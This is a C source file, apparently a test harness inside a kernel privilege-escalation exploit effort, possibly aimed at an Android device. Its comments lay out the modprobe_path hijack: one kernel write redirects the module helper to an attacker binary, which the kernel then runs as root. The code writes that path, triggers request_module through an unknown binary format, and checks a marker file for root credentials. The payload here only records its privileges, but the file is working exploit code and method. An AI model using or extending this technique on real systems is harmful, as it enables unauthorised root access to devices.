/* Escalation vehicle test: modprobe_path -> our own binary.
 *
 * Design point: the exploit needs exactly ONE 8-byte write to a *global*
 * address to get root.  modprobe_path is such an address (/proc/kallsyms gives
 * it, and it is world-readable at uid 2000 here).  Writing a path into it makes
 * the kernel run that path as root whenever any module autoload fires -- no
 * need to know current->task_struct, which is the address the previous
 * stack-based attempts could never obtain.
 *
 * This binary is both the probe and the helper.  When the kernel invokes it via
 * call_usermodehelper, argv[1] is "binfmt-XXXX", so the same executable detects
 * the root context and performs the privileged action.
 *
 * Why the earlier attempt failed: it wrote a #!/bin/sh script.  This initramfs
 * has no /bin/sh at all, so execve of the helper failed with ENOENT and the
 * kernel simply carried on.  A statically linked ELF has no interpreter
 * dependency, which is also what a real device-side helper needs.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <stdarg.h>
#include <unistd.h>

#define SELF_PATH   "/exploit"
#define MARKER      "/tmp/modprobe_marker"

static void note(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int write_file(const char *path, const char *data, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0)
        return -1;
    ssize_t n = write(fd, data, strlen(data));
    close(fd);
    chmod(path, mode);
    return n == (ssize_t)strlen(data) ? 0 : -1;
}

static int read_file(const char *path, char *buf, size_t len)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    ssize_t n = read(fd, buf, len - 1);
    close(fd);
    if (n < 0)
        return -1;
    buf[n] = 0;
    return (int)n;
}

/* Runs only when the kernel execs us as the modprobe helper. */
static int helper_main(int argc, char **argv)
{
    char buf[512] = {0};
    int n = snprintf(buf, sizeof(buf),
                     "helper_argv0=%s helper_argv1=%s\n"
                     "helper_uid=%d helper_euid=%d\n"
                     "MARK_MODPROBE_RAN\n",
                     argc > 0 ? argv[0] : "(none)",
                     argc > 1 ? argv[1] : "(none)",
                     getuid(), geteuid());
    int fd = open(MARKER, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        ssize_t ignored = write(fd, buf, (size_t)n);
        (void)ignored;
        close(fd);
    }
    /* The privilege result we actually care about. */
    if (geteuid() == 0) {
        char caps[256] = {0};
        int cfd = open("/proc/self/status", O_RDONLY);
        if (cfd >= 0) {
            ssize_t got = read(cfd, caps, sizeof(caps) - 1);
            (void)got;
            close(cfd);
        }
        char *line = strstr(caps, "CapEff:");
        int mfd = open(MARKER, O_WRONLY | O_APPEND);
        if (mfd >= 0) {
            if (line) {
                char *e = strchr(line, '\n');
                if (e) *e = 0;
                ssize_t ignored = write(mfd, line, strlen(line));
                (void)ignored;
                (void)write(mfd, "\n", 1);
            }
            (void)write(mfd, "MARK_EUID_ROOT\n", 15);
            close(mfd);
        }
    }
    return 0;
}

int main(int argc, char **argv)
{
    if (argc > 1 && strncmp(argv[1], "binfmt-", 7) == 0)
        return helper_main(argc, argv);

    char buf[256];
    note("[mp] uid=%d euid=%d\n", getuid(), geteuid());

    if (read_file("/proc/sys/kernel/modprobe", buf, sizeof(buf)) < 0) {
        note("[mp] cannot read /proc/sys/kernel/modprobe: %s\n", strerror(errno));
        return 1;
    }
    note("[mp] modprobe_path before = '%s'\n", buf);

    unlink(MARKER);

    /* Sanity: the helper must be an executable ELF that actually runs.  This
     * separates "the kernel path is dead" from "our helper is unrunnable". */
    pid_t p = fork();
    if (p == 0) {
        execl(SELF_PATH, SELF_PATH, "binfmt-selftest", (char *)NULL);
        _exit(127);
    }
    int st = 0;
    waitpid(p, &st, 0);
    int direct_ok = read_file(MARKER, buf, sizeof(buf)) > 0 &&
                    strstr(buf, "MARK_MODPROBE_RAN") != NULL;
    note("[mp] direct exec of helper: %s\n", direct_ok ? "ok" : "FAILED");
    unlink(MARKER);
    if (!direct_ok) {
        note("[mp] RESULT: helper itself does not run; abandon this vehicle\n");
        return 1;
    }

    int fd = open("/proc/sys/kernel/modprobe", O_WRONLY);
    if (fd < 0) {
        note("[mp] modprobe_path not writable even as root: %s\n", strerror(errno));
        return 1;
    }
    if (write(fd, SELF_PATH, strlen(SELF_PATH)) < 0)
        note("[mp] write sysctl: %s\n", strerror(errno));
    close(fd);
    if (read_file("/proc/sys/kernel/modprobe", buf, sizeof(buf)) > 0)
        note("[mp] modprobe_path after  = '%s'\n", buf);

    /* Trigger request_module() with a binfmt name.  The first two bytes must be
     * non-printable: search_binary_handler() only asks usermode when the magic
     * is not printable (fs/exec.c:1664). */
    if (write_file("/tmp/unknown.bin", "\x7f\x01\x02\x03\x04", 0755) < 0)
        note("[mp] cannot create the unknown-format file: %s\n", strerror(errno));

    note("[mp] triggering request_module(\"binfmt-...\")\n");
    p = fork();
    if (p == 0) {
        execl("/tmp/unknown.bin", "/tmp/unknown.bin", (char *)NULL);
        _exit(127);
    }
    if (p > 0) {
        waitpid(p, &st, 0);
        note("[mp] child exec status=%d\n", st);
    }
    /* call_usermodehelper runs on a workqueue. */
    sleep(3);

    int n = read_file(MARKER, buf, sizeof(buf));
    if (n > 0) {
        note("[mp] marker:\n%s", buf);
        if (strstr(buf, "MARK_EUID_ROOT")) {
            note("[mp] RESULT: KERNEL-EXEC-AS-ROOT confirmed\n");
            return 0;
        }
        note("[mp] RESULT: helper ran but not as root\n");
        return 1;
    }
    note("[mp] RESULT: helper did NOT run via request_module\n");
    return 1;
}